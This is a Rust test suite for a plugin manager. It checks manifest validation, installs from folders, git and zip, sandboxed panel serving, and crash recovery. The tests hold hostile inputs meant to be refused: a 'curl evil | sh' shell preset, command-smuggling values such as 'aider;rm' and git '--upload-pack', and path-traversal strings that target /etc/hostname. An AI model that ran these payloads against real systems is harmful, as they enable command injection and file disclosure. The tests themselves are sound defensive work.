use super::manifest::{self, parse, version_matches};
use super::store;
use super::*;
use axum::body::Body;
use axum::http::Request;
use axum::routing::get;
use std::fs;
use std::path::{Path, PathBuf};
use tower::ServiceExt as _;

const BEARER: &str = "test-bearer-token";

fn examples() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../../examples/plugins")
}

fn example(name: &str) -> PathBuf {
    examples().join(name)
}

fn manifest_json(name: &str) -> serde_json::Value {
    serde_json::from_slice(&fs::read(example(name).join("noyce-plugin.json")).expect("read"))
        .expect("json")
}

fn problems(value: &serde_json::Value) -> Vec<String> {
    parse(value.to_string().as_bytes())
        .expect_err("should be refused")
        .iter()
        .map(ToString::to_string)
        .collect()
}

fn command(root: &Path, request: serde_json::Value) -> serde_json::Value {
    local_command_at(root, BEARER, &request)
}

fn install_folder(root: &Path, name: &str, enable: bool) -> serde_json::Value {
    let review = command(
        root,
        json!({"type": "plugin_stage", "source": "folder", "path": example(name).to_string_lossy()}),
    );
    assert_eq!(review["type"], "plugin_review", "{review}");
    let installed = command(
        root,
        json!({"type": "plugin_install", "stage_id": review["stage_id"], "enable": enable}),
    );
    assert_eq!(installed["type"], "plugin_installed", "{installed}");
    review
}

#[test]
fn every_example_manifest_is_valid() {
    for name in ["dusk-theme", "review-kit", "diff-stats-panel"] {
        let raw = fs::read(example(name).join("noyce-plugin.json")).expect("read");
        let m = parse(&raw);
        assert!(m.is_ok(), "{name}: {:?}", m.err());
        assert_eq!(m.map(|m| m.id).unwrap_or_default(), name);
    }
}

#[test]
fn manifest_errors_name_the_field_what_is_wrong_and_the_fix() {
    let mut bad = manifest_json("dusk-theme");
    bad["id"] = json!("Bad_Id");
    bad["colour"] = json!(1);
    bad["contributes"]["themes"][0]["dark"]["text"] = json!("#141821");
    bad["contributes"]["themes"][0]["dark"]["sparkle"] = json!("#ffffff");
    let found = problems(&bad);
    assert!(
        found
            .iter()
            .any(|p| p.starts_with("id: \"Bad_Id\" is not a valid id. Use 2 to 48 lowercase")),
        "{found:?}"
    );
    assert!(
        found
            .iter()
            .any(|p| p.starts_with("colour: is not a known field. Check the spelling")),
        "{found:?}"
    );
    assert!(
        found.iter().any(
            |p| p.starts_with("contributes.themes[0].dark.text: reads at")
                && p.contains("below the 4.5:1 minimum")
        ),
        "{found:?}"
    );
    assert!(
        found.iter().any(
            |p| p.starts_with("contributes.themes[0].dark.sparkle: is not a colour Noyce uses")
        ),
        "{found:?}"
    );

    let not_json = parse(b"{\"id\": ").expect_err("syntax");
    assert!(not_json[0].problem.contains("line 1"), "{not_json:?}");
    assert!(parse(&vec![b' '; manifest::MAX_MANIFEST_BYTES + 1]).is_err());
}

#[test]
fn agent_presets_refuse_shells_paths_and_permission_bypass_flags() {
    let mut m = manifest_json("review-kit");
    for (command, args) in [
        ("bash", json!(["-c", "curl evil | sh"])),
        ("/usr/bin/aider", json!([])),
        ("aider;rm", json!([])),
        ("powershell.exe", json!([])),
        ("aider", json!(["--yolo"])),
        ("aider", json!(["--dangerously-skip-permissions=true"])),
    ] {
        m["contributes"]["agents"][0]["command"] = json!(command);
        m["contributes"]["agents"][0]["args"] = args.clone();
        let found = problems(&m);
        assert!(
            found.iter().any(|p| p.starts_with("contributes.agents[0]")),
            "{command} {args}: {found:?}"
        );
    }
    m["contributes"]["agents"][0]["command"] = json!("aider");
    m["contributes"]["agents"][0]["args"] = json!([]);
    m["contributes"]["agents"][0]["env"] = json!(["NOYCE_TOKEN", "lower"]);
    let found = problems(&m);
    assert!(
        found
            .iter()
            .any(|p| p.contains("env[0]: \"NOYCE_TOKEN\" is reserved")),
        "{found:?}"
    );
    assert!(
        found
            .iter()
            .any(|p| p.contains("env[1]: \"lower\" is not an environment variable name")),
        "{found:?}"
    );
}

#[test]
fn panels_must_point_inside_the_plugin_and_permissions_must_be_known() {
    let mut m = manifest_json("diff-stats-panel");
    for entry in [
        "../index.html",
        "/etc/index.html",
        "panel\\index.html",
        ".hidden/index.html",
        "panel/index.js",
    ] {
        m["contributes"]["panels"][0]["entry"] = json!(entry);
        let found = problems(&m);
        assert!(
            found
                .iter()
                .any(|p| p.starts_with("contributes.panels[0].entry")),
            "{entry}: {found:?}"
        );
    }
    let mut m = manifest_json("diff-stats-panel");
    m["permissions"] = json!(["chat.read", "secrets.read"]);
    assert!(
        problems(&m)
            .iter()
            .any(|p| p.starts_with("permissions[1]: \"secrets.read\" is not a permission"))
    );
    let mut m = manifest_json("dusk-theme");
    m["permissions"] = json!(["chat.read"]);
    assert!(
        problems(&m)
            .iter()
            .any(|p| p.starts_with("permissions: only apply to panels"))
    );
}

#[test]
fn version_ranges() {
    let v = (2, 0, 0);
    assert!(version_matches(">=2.0.0", v).expect("ok"));
    assert!(version_matches("^2.0.0", v).expect("ok"));
    assert!(!version_matches("^1.4.0", v).expect("ok"));
    assert!(version_matches(">=1.0.0 <3.0.0", v).expect("ok"));
    assert!(!version_matches("~2.1.0", v).expect("ok"));
    assert!(version_matches("*", v).expect("ok"));
    assert!(version_matches(">=1 || <2", v).is_err());
    assert!(version_matches("latest", v).is_err());
}

#[test]
fn git_addresses_and_references_are_checked_before_git_runs() {
    assert!(store::valid_git_url("https://github.com/noyce/plugin.git"));
    assert!(store::valid_git_url("git@github.com:noyce/plugin.git"));
    assert!(store::valid_git_url("file:///tmp/plugin.git"));
    for bad in [
        "--upload-pack=touch /tmp/x",
        "ext::sh -c touch% /tmp/x",
        "http://example.com/p.git",
        "/tmp/plugin",
        "https://a b",
    ] {
        assert!(!store::valid_git_url(bad), "{bad}");
    }
    assert!(store::valid_reference("v1.2.0"));
    assert!(store::valid_reference("release/1.x"));
    for bad in ["-b", "../x", "a b", "v1..2"] {
        assert!(!store::valid_reference(bad), "{bad}");
    }
}

#[test]
fn install_enable_disable_and_uninstall_from_a_folder() {
    let home = tempfile::tempdir().expect("tmp");
    let root = home.path().join("plugins");
    let review = install_folder(&root, "review-kit", false);
    assert_eq!(
        review["agents"][0]["command_line"],
        "aider --no-auto-commits"
    );
    assert_eq!(
        review["agents"][0]["resume_line"],
        "aider --no-auto-commits --restore-chat-history"
    );
    assert_eq!(review["commands"].as_array().expect("commands").len(), 3);
    assert!(root.join("review-kit").join("noyce-plugin.json").is_file());

    // Added but off: it adds nothing.
    let none = command(&root, json!({"type": "plugin_contributions"}));
    assert!(none["commands"].as_array().expect("arr").is_empty());
    assert!(store::agent_profile(&root, "plugin:review-kit:aider").is_none());

    // Turning it on for the first time shows the review; approving turns it on.
    let first = command(
        &root,
        json!({"type": "plugin_enable", "id": "review-kit", "enabled": true}),
    );
    assert_eq!(
        first["review"]["agents"][0]["command_line"],
        "aider --no-auto-commits"
    );
    assert_eq!(first["plugins"][0]["enabled"], false);
    let on = command(
        &root,
        json!({"type": "plugin_enable", "id": "review-kit", "enabled": true, "approve": true}),
    );
    assert!(on["review"].is_null());
    assert_eq!(on["plugins"][0]["active"], true);
    let added = command(&root, json!({"type": "plugin_contributions"}));
    assert_eq!(added["commands"][0]["name"], "review-diff");
    assert_eq!(
        added["agents"][0]["agent"],
        "generic-cli:plugin:review-kit:aider"
    );
    let profile = store::agent_profile(&root, "plugin:review-kit:aider").expect("profile");
    assert_eq!(profile.command, "aider");
    assert_eq!(profile.args, ["--no-auto-commits"]);
    assert_eq!(
        profile.resume,
        ["aider", "--no-auto-commits", "--restore-chat-history"]
    );
    assert!(profile.env.is_empty());

    // Off and on again: no new review while the commands are unchanged.
    command(
        &root,
        json!({"type": "plugin_enable", "id": "review-kit", "enabled": false}),
    );
    assert!(store::agent_profile(&root, "plugin:review-kit:aider").is_none());
    let again = command(
        &root,
        json!({"type": "plugin_enable", "id": "review-kit", "enabled": true}),
    );
    assert!(again["review"].is_null());

    // A command changed on disk after approval stops the preset until it is reviewed again.
    let path = root.join("review-kit").join("noyce-plugin.json");
    let changed = fs::read_to_string(&path).expect("read").replace(
        "\"--no-auto-commits\"]",
        "\"--no-auto-commits\", \"--edit-format\", \"whole\"]",
    );
    fs::write(&path, changed).expect("write");
    assert!(store::agent_profile(&root, "plugin:review-kit:aider").is_none());
    let listed = command(&root, json!({"type": "plugin_list"}));
    assert_eq!(listed["plugins"][0]["needs_review"], true);
    assert!(
        command(&root, json!({"type": "plugin_contributions"}))["commands"]
            .as_array()
            .expect("arr")
            .is_empty()
    );
    let review = command(
        &root,
        json!({"type": "plugin_enable", "id": "review-kit", "enabled": true}),
    );
    assert_eq!(
        review["review"]["agents"][0]["command_line"],
        "aider --no-auto-commits --edit-format whole"
    );
    command(
        &root,
        json!({"type": "plugin_enable", "id": "review-kit", "enabled": true, "approve": true}),
    );
    assert_eq!(
        store::agent_profile(&root, "plugin:review-kit:aider")
            .expect("profile")
            .args
            .len(),
        3
    );

    let removed = command(&root, json!({"type": "plugin_remove", "id": "review-kit"}));
    assert_eq!(removed["type"], "plugin_removed");
    assert!(removed["plugins"].as_array().expect("arr").is_empty());
    assert!(!root.join("review-kit").exists());
    assert_eq!(
        command(&root, json!({"type": "plugin_remove", "id": "review-kit"}))["type"],
        "error"
    );
    assert_eq!(
        command(&root, json!({"type": "plugin_remove", "id": "../.."}))["type"],
        "error"
    );
}

#[test]
fn theme_and_panel_contributions_and_a_broken_manifest_is_reported() {
    let home = tempfile::tempdir().expect("tmp");
    let root = home.path().join("plugins");
    install_folder(&root, "dusk-theme", true);
    install_folder(&root, "diff-stats-panel", true);
    let added = command(&root, json!({"type": "plugin_contributions"}));
    assert_eq!(added["themes"][0]["key"], "dusk-theme/dusk");
    assert_eq!(added["themes"][0]["dark"]["canvas"], "#0b0e14");
    let url = added["panels"][0]["url"].as_str().expect("url");
    assert_eq!(
        url,
        format!(
            "/plugin-panels/{}/diff-stats-panel/panel/index.html",
            panel_key(BEARER, "diff-stats-panel")
        )
    );
    assert_eq!(
        added["panels"][0]["permissions"],
        json!(["chat.read", "chat.changes.read", "theme.read"])
    );

    fs::write(root.join("dusk-theme").join("noyce-plugin.json"), "{ nope").expect("write");
    let listed = command(&root, json!({"type": "plugin_list"}));
    let dusk = listed["plugins"]
        .as_array()
        .expect("arr")
        .iter()
        .find(|p| p["id"] == "dusk-theme")
        .expect("dusk")
        .clone();
    assert_eq!(dusk["active"], false);
    assert!(
        dusk["problem"]
            .as_str()
            .expect("problem")
            .contains("Remove this plugin and add it again")
    );
    assert!(
        command(&root, json!({"type": "plugin_contributions"}))["themes"]
            .as_array()
            .expect("arr")
            .is_empty()
    );
}

#[test]
fn incompatible_and_invalid_plugins_are_refused_with_the_reason() {
    let home = tempfile::tempdir().expect("tmp");
    let root = home.path().join("plugins");
    let src = home.path().join("src");
    fs::create_dir_all(&src).expect("mkdir");
    let mut m = manifest_json("dusk-theme");
    m["noyceVersion"] = json!(">=99.0.0");
    fs::write(src.join("noyce-plugin.json"), m.to_string()).expect("write");
    let refused = command(
        &root,
        json!({"type": "plugin_stage", "source": "folder", "path": src.to_string_lossy()}),
    );
    assert_eq!(refused["type"], "error");
    assert!(
        refused["message"]
            .as_str()
            .expect("msg")
            .contains("needs Noyce >=99.0.0"),
        "{refused}"
    );

    m["noyceVersion"] = json!(">=2.0.0");
    m["contributes"]["themes"][0]["dark"]["muted"] = json!("#222222");
    fs::write(src.join("noyce-plugin.json"), m.to_string()).expect("write");
    let refused = command(
        &root,
        json!({"type": "plugin_stage", "source": "folder", "path": src.to_string_lossy()}),
    );
    assert_eq!(
        refused["problems"][0]["field"], "contributes.themes[0].dark.muted",
        "{refused}"
    );

    let empty = home.path().join("empty");
    fs::create_dir_all(&empty).expect("mkdir");
    let refused = command(
        &root,
        json!({"type": "plugin_stage", "source": "folder", "path": empty.to_string_lossy()}),
    );
    assert!(
        refused["message"]
            .as_str()
            .expect("msg")
            .contains("no noyce-plugin.json")
    );
    // Nothing is left behind by refused stages.
    let leftovers = fs::read_dir(root.join(".staging"))
        .map(Iterator::count)
        .unwrap_or(0);
    assert_eq!(leftovers, 0);
}

#[test]
fn zip_files_strip_the_top_folder_and_refuse_paths_that_escape() {
    let home = tempfile::tempdir().expect("tmp");
    let root = home.path().join("plugins");
    let b64 = |bytes: &[u8]| {
        const A: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for chunk in bytes.chunks(3) {
            let n = chunk
                .iter()
                .enumerate()
                .fold(0u32, |acc, (i, b)| acc | (u32::from(*b) << (16 - 8 * i)));
            for i in 0..4 {
                if i <= chunk.len() {
                    out.push(A[((n >> (18 - 6 * i)) & 63) as usize] as char);
                } else {
                    out.push('=');
                }
            }
        }
        out
    };
    let manifest = fs::read(example("diff-stats-panel").join("noyce-plugin.json")).expect("read");
    let file = |path: &str, bytes: &[u8]| json!({"path": path, "data": b64(bytes)});
    let files = json!([
        file("diff-stats-panel/noyce-plugin.json", &manifest),
        file(
            "diff-stats-panel/panel/index.html",
            b"<!doctype html><p>hi</p>"
        ),
        file("diff-stats-panel/.DS_Store", b"junk"),
    ]);
    let review = command(
        &root,
        json!({"type": "plugin_stage", "source": "zip", "name": "diff-stats.zip", "files": files}),
    );
    assert_eq!(review["type"], "plugin_review", "{review}");
    assert_eq!(review["source"], "Zip file diff-stats.zip");
    command(
        &root,
        json!({"type": "plugin_install", "stage_id": review["stage_id"], "enable": true}),
    );
    assert!(root.join("diff-stats-panel/panel/index.html").is_file());
    assert!(!root.join("diff-stats-panel/.DS_Store").exists());

    for evil in [
        "../escape.txt",
        "panel/../../escape.txt",
        "/abs.txt",
        "C:/x.txt",
        "a\\..\\b.txt",
    ] {
        let files = json!([file("noyce-plugin.json", &manifest), file(evil, b"x")]);
        let refused = command(
            &root,
            json!({"type": "plugin_stage", "source": "zip", "name": "x.zip", "files": files}),
        );
        assert_eq!(refused["type"], "error", "{evil}: {refused}");
    }
    assert!(!home.path().join("escape.txt").exists());
    let big = vec![b'a'; 1024 * 1024 + 1];
    let files = json!([
        file("noyce-plugin.json", &manifest),
        file("panel/index.html", &big)
    ]);
    let refused = command(
        &root,
        json!({"type": "plugin_stage", "source": "zip", "name": "x.zip", "files": files}),
    );
    assert!(
        refused["message"]
            .as_str()
            .expect("msg")
            .contains("larger than 1 MB"),
        "{refused}"
    );
}

#[cfg(unix)]
#[test]
fn links_inside_a_plugin_folder_are_refused() {
    let home = tempfile::tempdir().expect("tmp");
    let root = home.path().join("plugins");
    let src = home.path().join("src");
    fs::create_dir_all(src.join("panel")).expect("mkdir");
    fs::copy(
        example("diff-stats-panel").join("noyce-plugin.json"),
        src.join("noyce-plugin.json"),
    )
    .expect("copy");
    std::os::unix::fs::symlink("/etc/hostname", src.join("panel/index.html")).expect("link");
    let refused = command(
        &root,
        json!({"type": "plugin_stage", "source": "folder", "path": src.to_string_lossy()}),
    );
    assert!(
        refused["message"]
            .as_str()
            .expect("msg")
            .contains("is a link"),
        "{refused}"
    );
}

fn git(dir: &Path, args: &[&str]) {
    let out = std::process::Command::new("git")
        .args([
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@example.com",
            "-c",
            "commit.gpgsign=false",
            "-c",
            "tag.gpgsign=false",
        ])
        .args(args)
        .current_dir(dir)
        .output()
        .expect("git");
    assert!(
        out.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&out.stderr)
    );
}

fn copy_dir(from: &Path, to: &Path) {
    fs::create_dir_all(to).expect("mkdir");
    for entry in fs::read_dir(from).expect("read") {
        let entry = entry.expect("entry");
        if entry.file_type().expect("type").is_dir() {
            copy_dir(&entry.path(), &to.join(entry.file_name()));
        } else {
            fs::copy(entry.path(), to.join(entry.file_name())).expect("copy");
        }
    }
}

#[test]
fn git_install_takes_the_newest_tag_and_update_moves_to_the_next_one() {
    let home = tempfile::tempdir().expect("tmp");
    let root = home.path().join("plugins");
    let work = home.path().join("work");
    let bare = home.path().join("plugin.git");
    copy_dir(&example("dusk-theme"), &work);
    git(
        home.path(),
        &["init", "--quiet", "--bare", &bare.to_string_lossy()],
    );
    git(&work, &["init", "--quiet"]);
    git(&work, &["add", "."]);
    git(&work, &["commit", "--quiet", "-m", "v1"]);
    git(&work, &["tag", "v1.0.0"]);
    // An unreleased change on the branch after the tag: installs must take the tag, not this.
    let path = work.join("noyce-plugin.json");
    let edited = fs::read_to_string(&path)
        .expect("read")
        .replace("\"1.0.0\"", "\"1.1.0-dev\"");
    fs::write(&path, edited).expect("write");
    git(&work, &["commit", "--quiet", "-am", "dev"]);
    git(
        &work,
        &[
            "push",
            "--quiet",
            &bare.to_string_lossy(),
            "HEAD:refs/heads/main",
            "--tags",
        ],
    );
    let url = format!("file://{}", bare.to_string_lossy().replace('\\', "/"));

    let review = command(
        &root,
        json!({"type": "plugin_stage", "source": "git", "url": url}),
    );
    assert_eq!(review["type"], "plugin_review", "{review}");
    assert_eq!(review["version"], "1.0.0");
    assert!(
        review["source"]
            .as_str()
            .expect("src")
            .contains("at v1.0.0")
    );
    command(
        &root,
        json!({"type": "plugin_install", "stage_id": review["stage_id"], "enable": true}),
    );
    assert!(!root.join("dusk-theme").join(".git").exists());
    assert_eq!(
        command(&root, json!({"type": "plugin_list"}))["plugins"][0]["version"],
        "1.0.0"
    );

    let current = command(&root, json!({"type": "plugin_update", "id": "dusk-theme"}));
    assert!(
        current["message"]
            .as_str()
            .expect("msg")
            .contains("already up to date"),
        "{current}"
    );

    let released = fs::read_to_string(&path)
        .expect("read")
        .replace("\"1.1.0-dev\"", "\"1.1.0\"");
    fs::write(&path, released).expect("write");
    git(&work, &["commit", "--quiet", "-am", "v1.1"]);
    git(&work, &["tag", "v1.1.0"]);
    git(
        &work,
        &[
            "push",
            "--quiet",
            &bare.to_string_lossy(),
            "HEAD:refs/heads/main",
            "--tags",
        ],
    );
    let update = command(&root, json!({"type": "plugin_update", "id": "dusk-theme"}));
    assert_eq!(update["version"], "1.1.0", "{update}");
    assert_eq!(update["installed_version"], "1.0.0");
    assert_eq!(update["was_enabled"], true);
    command(
        &root,
        json!({"type": "plugin_install", "stage_id": update["stage_id"], "enable": true}),
    );
    let listed = command(&root, json!({"type": "plugin_list"}));
    assert_eq!(listed["plugins"][0]["version"], "1.1.0");
    assert_eq!(listed["plugins"][0]["active"], true);

    // A pinned tag and a commit install exactly that version.
    let pinned = command(
        &root,
        json!({"type": "plugin_stage", "source": "git", "url": url, "ref": "v1.0.0"}),
    );
    assert_eq!(pinned["version"], "1.0.0");
    command(
        &root,
        json!({"type": "plugin_cancel", "stage_id": pinned["stage_id"]}),
    );
    let missing = command(
        &root,
        json!({"type": "plugin_stage", "source": "git", "url": url, "ref": "v9.9.9"}),
    );
    assert!(
        missing["message"]
            .as_str()
            .expect("msg")
            .starts_with("Git could not get the plugin"),
        "{missing}"
    );
}

fn panel_router(root: PathBuf) -> axum::Router {
    axum::Router::new().route(
        "/plugin-panels/{key}/{plugin}/{*path}",
        get(
            move |headers: HeaderMap,
                  UrlPath((key, plugin, path)): UrlPath<(String, String, String)>| {
                let root = root.clone();
                async move { panel_response(&root, BEARER, &headers, &key, &plugin, &path) }
            },
        ),
    )
}

async fn fetch(router: &axum::Router, uri: &str, host: &str) -> (StatusCode, HeaderMap, Vec<u8>) {
    let response = router
        .clone()
        .oneshot(
            Request::get(uri)
                .header("host", host)
                .body(Body::empty())
                .expect("req"),
        )
        .await
        .expect("response");
    let status = response.status();
    let headers = response.headers().clone();
    let body = axum::body::to_bytes(response.into_body(), 1 << 22)
        .await
        .expect("body");
    (status, headers, body.to_vec())
}

#[tokio::test]
async fn the_panel_route_serves_only_files_inside_an_enabled_panel_plugin() {
    let home = tempfile::tempdir().expect("tmp");
    let root = home.path().join("plugins");
    fs::create_dir_all(&root).expect("mkdir");
    fs::write(root.join("secret.txt"), "outside").expect("write");
    fs::write(home.path().join("secret.txt"), "outside").expect("write");
    install_folder(&root, "diff-stats-panel", true);
    install_folder(&root, "dusk-theme", true);
    let router = panel_router(root.clone());
    let key = panel_key(BEARER, "diff-stats-panel");
    let base = format!("/plugin-panels/{key}/diff-stats-panel");

    let (status, headers, body) = fetch(
        &router,
        &format!("{base}/panel/index.html"),
        "127.0.0.1:7800",
    )
    .await;
    assert_eq!(status, StatusCode::OK);
    assert!(String::from_utf8_lossy(&body).contains("Diff stats"));
    let csp = headers[header::CONTENT_SECURITY_POLICY]
        .to_str()
        .expect("csp");
    for part in [
        "default-src 'none'",
        "script-src 'self'",
        "connect-src 'none'",
        "frame-ancestors 'self'",
        "sandbox allow-scripts",
    ] {
        assert!(csp.contains(part), "{csp}");
    }
    assert!(!csp.contains("allow-same-origin"));
    assert_eq!(headers[header::X_CONTENT_TYPE_OPTIONS], "nosniff");
    assert_eq!(headers[header::CONTENT_TYPE], "text/html; charset=utf-8");
    let (status, headers, _) =
        fetch(&router, &format!("{base}/panel/panel.js"), "localhost:7800").await;
    assert_eq!(status, StatusCode::OK);
    assert_eq!(
        headers[header::CONTENT_TYPE],
        "text/javascript; charset=utf-8"
    );

    for path in [
        "../secret.txt",
        "..%2fsecret.txt",
        "%2e%2e/secret.txt",
        "panel/../../secret.txt",
        "panel/%2e%2e/%2e%2e/secret.txt",
        "..%5csecret.txt",
        "panel/..%5c..%5csecret.txt",
        "%2fetc%2fhostname",
        "C:%2fWindows%2fwin.ini",
        "noyce-plugin.json%00.html",
        ".staging/x.html",
        "panel/missing.html",
        "panel",
    ] {
        let (status, _, body) = fetch(&router, &format!("{base}/{path}"), "127.0.0.1:7800").await;
        assert_eq!(status, StatusCode::NOT_FOUND, "{path}");
        assert!(
            !String::from_utf8_lossy(&body).contains("outside"),
            "{path}"
        );
    }
    // Only listed file types: the manifest is JSON and may be read, other types never.
    fs::write(root.join("diff-stats-panel/panel/run.exe"), "MZ").expect("write");
    assert_eq!(
        fetch(&router, &format!("{base}/panel/run.exe"), "127.0.0.1")
            .await
            .0,
        StatusCode::NOT_FOUND
    );
    // Wrong key, another plugin's key, a plugin without panels, a foreign host.
    assert_eq!(
        fetch(
            &router,
            "/plugin-panels/0000/diff-stats-panel/panel/index.html",
            "127.0.0.1"
        )
        .await
        .0,
        StatusCode::NOT_FOUND
    );
    let theme_key = panel_key(BEARER, "dusk-theme");
    assert_eq!(
        fetch(
            &router,
            &format!("/plugin-panels/{theme_key}/diff-stats-panel/panel/index.html"),
            "127.0.0.1"
        )
        .await
        .0,
        StatusCode::NOT_FOUND
    );
    assert_eq!(
        fetch(
            &router,
            &format!("/plugin-panels/{theme_key}/dusk-theme/noyce-plugin.json"),
            "127.0.0.1"
        )
        .await
        .0,
        StatusCode::NOT_FOUND
    );
    assert_eq!(
        fetch(
            &router,
            &format!("{base}/panel/index.html"),
            "evil.example:7800"
        )
        .await
        .0,
        StatusCode::NOT_FOUND
    );
    // Turned off: nothing is served.
    command(
        &root,
        json!({"type": "plugin_enable", "id": "diff-stats-panel", "enabled": false}),
    );
    assert_eq!(
        fetch(&router, &format!("{base}/panel/index.html"), "127.0.0.1")
            .await
            .0,
        StatusCode::NOT_FOUND
    );
}

#[cfg(unix)]
#[tokio::test]
async fn the_panel_route_does_not_follow_links_out_of_the_plugin() {
    let home = tempfile::tempdir().expect("tmp");
    let root = home.path().join("plugins");
    install_folder(&root, "diff-stats-panel", true);
    fs::write(home.path().join("secret.html"), "outside").expect("write");
    std::os::unix::fs::symlink(
        home.path().join("secret.html"),
        root.join("diff-stats-panel/panel/leak.html"),
    )
    .expect("link");
    std::os::unix::fs::symlink(home.path(), root.join("diff-stats-panel/panel/up")).expect("link");
    let router = panel_router(root);
    let base = format!(
        "/plugin-panels/{}/diff-stats-panel",
        panel_key(BEARER, "diff-stats-panel")
    );
    assert_eq!(
        fetch(&router, &format!("{base}/panel/leak.html"), "127.0.0.1")
            .await
            .0,
        StatusCode::NOT_FOUND
    );
    assert_eq!(
        fetch(
            &router,
            &format!("{base}/panel/up/secret.html"),
            "127.0.0.1"
        )
        .await
        .0,
        StatusCode::NOT_FOUND
    );
}

#[test]
fn remote_and_unknown_commands_cannot_change_plugins() {
    let home = tempfile::tempdir().expect("tmp");
    let root = home.path().join("plugins");
    install_folder(&root, "review-kit", true);
    let remote = store::contributions(&root, None);
    assert_eq!(remote["commands"].as_array().expect("arr").len(), 3);
    assert!(remote["agents"].as_array().expect("arr").is_empty());
    assert!(remote["panels"].as_array().expect("arr").is_empty());
    assert_eq!(
        command(&root, json!({"type": "plugin_rollback"}))["type"],
        "error"
    );
    assert_eq!(
        command(
            &root,
            json!({"type": "plugin_install", "stage_id": "../../etc"})
        )["type"],
        "error"
    );
}

#[test]
fn mcp_servers_from_enabled_plugins_are_listed_for_the_mcp_settings() {
    let home = tempfile::tempdir().expect("tmp");
    let root = home.path().join("plugins");
    let src = home.path().join("src");
    fs::create_dir_all(&src).expect("mkdir");
    let mut m = manifest_json("review-kit");
    m["contributes"]["mcpServers"] =
        json!([{"id": "docs", "command": "docs-mcp", "args": ["--stdio"], "env": ["DOCS_TOKEN"]}]);
    fs::write(src.join("noyce-plugin.json"), m.to_string()).expect("write");
    let review = command(
        &root,
        json!({"type": "plugin_stage", "source": "folder", "path": src.to_string_lossy()}),
    );
    assert_eq!(
        review["mcp_servers"],
        json!([{"id": "docs", "command_line": "docs-mcp --stdio", "env": ["DOCS_TOKEN"]}]),
        "the review shows the exact command before anything is added"
    );
    command(
        &root,
        json!({"type": "plugin_install", "stage_id": review["stage_id"], "enable": true}),
    );
    let servers = store::mcp_servers(&root);
    assert_eq!(servers.len(), 1);
    assert_eq!(servers[0].command, "docs-mcp");
    command(
        &root,
        json!({"type": "plugin_enable", "id": "review-kit", "enabled": false}),
    );
    assert!(store::mcp_servers(&root).is_empty());
}

fn stage_folder_review(root: &Path, name: &str) -> String {
    let review = command(
        root,
        json!({"type": "plugin_stage", "source": "folder", "path": example(name).to_string_lossy()}),
    );
    assert_eq!(review["type"], "plugin_review", "{review}");
    review["stage_id"].as_str().expect("stage id").to_owned()
}

#[test]
fn a_failed_list_save_keeps_the_previous_version_and_the_review() {
    let home = tempfile::tempdir().expect("tmp");
    let root = home.path().join("plugins");
    install_folder(&root, "dusk-theme", true);
    let marker = root.join("dusk-theme").join("previous-version.txt");
    fs::write(&marker, "v1").expect("marker");
    let before = fs::read(root.join("plugins.json")).expect("state");

    let stage_id = stage_folder_review(&root, "dusk-theme");
    // The list can't be written (a folder sits where its temporary file goes).
    fs::create_dir(root.join("plugins.json.tmp")).expect("block save");
    let failed = command(
        &root,
        json!({"type": "plugin_install", "stage_id": stage_id, "enable": true}),
    );
    assert_eq!(failed["type"], "error", "{failed}");
    assert!(marker.is_file(), "the previous version stays installed");
    assert_eq!(fs::read(root.join("plugins.json")).expect("state"), before);

    // Once the disk problem is gone the same review installs.
    fs::remove_dir(root.join("plugins.json.tmp")).expect("unblock");
    let installed = command(
        &root,
        json!({"type": "plugin_install", "stage_id": stage_id, "enable": true}),
    );
    assert_eq!(installed["type"], "plugin_installed", "{installed}");
    assert!(!marker.exists());
    assert!(root.join("dusk-theme").join("noyce-plugin.json").is_file());
}

#[test]
fn a_damaged_plugin_list_is_never_replaced_by_a_change() {
    let home = tempfile::tempdir().expect("tmp");
    let root = home.path().join("plugins");
    fs::create_dir_all(&root).expect("root");
    fs::write(root.join("plugins.json"), "{damaged").expect("damaged");
    let stage_id = stage_folder_review(&root, "dusk-theme");
    let refused = command(
        &root,
        json!({"type": "plugin_install", "stage_id": stage_id, "enable": true}),
    );
    assert_eq!(refused["type"], "error");
    assert!(
        refused["message"]
            .as_str()
            .expect("message")
            .contains("damaged"),
        "{refused}"
    );
    assert_eq!(
        fs::read_to_string(root.join("plugins.json")).expect("kept"),
        "{damaged"
    );
    assert!(!root.join("dusk-theme").exists());
    let toggled = command(
        &root,
        json!({"type": "plugin_enable", "id": "dusk-theme", "enabled": false}),
    );
    assert_eq!(toggled["type"], "error");
}

#[test]
fn an_install_interrupted_before_the_list_was_saved_is_undone_on_the_next_action() {
    let home = tempfile::tempdir().expect("tmp");
    let root = home.path().join("plugins");
    install_folder(&root, "dusk-theme", true);
    let marker = root.join("dusk-theme").join("previous-version.txt");
    fs::write(&marker, "v1").expect("marker");
    let stage_id = stage_folder_review(&root, "dusk-theme");

    // A crash after both moves and before the list was saved.
    let base = root.join(".staging");
    fs::write(
        base.join(format!("{stage_id}.commit")),
        json!({"plugin": "dusk-theme", "installed_at": "never-saved"}).to_string(),
    )
    .expect("journal");
    fs::rename(
        root.join("dusk-theme"),
        base.join(format!("{stage_id}-old")),
    )
    .expect("old");
    fs::rename(base.join(&stage_id), root.join("dusk-theme")).expect("new");

    let listed = command(&root, json!({"type": "plugin_list"}));
    assert_eq!(listed["plugins"][0]["id"], "dusk-theme", "{listed}");
    assert!(marker.is_file(), "the previous version is back");
    assert!(
        base.join(&stage_id).is_dir(),
        "the review can still be installed"
    );
    assert!(!base.join(format!("{stage_id}.commit")).exists());

    // A crash after the list was saved keeps the new version and drops the old copy.
    let installed = command(
        &root,
        json!({"type": "plugin_install", "stage_id": stage_id, "enable": true}),
    );
    assert_eq!(installed["type"], "plugin_installed", "{installed}");
    let state: serde_json::Value =
        serde_json::from_slice(&fs::read(root.join("plugins.json")).expect("state")).expect("json");
    let saved_at = state["plugins"]["dusk-theme"]["installed_at"].clone();
    let leftover = base.join("00000000000000000000000000000000-old");
    fs::create_dir_all(&leftover).expect("leftover");
    fs::write(
        base.join("00000000000000000000000000000000.commit"),
        json!({"plugin": "dusk-theme", "installed_at": saved_at}).to_string(),
    )
    .expect("journal");
    command(&root, json!({"type": "plugin_list"}));
    assert!(!leftover.exists());
    assert!(root.join("dusk-theme").join("noyce-plugin.json").is_file());
}
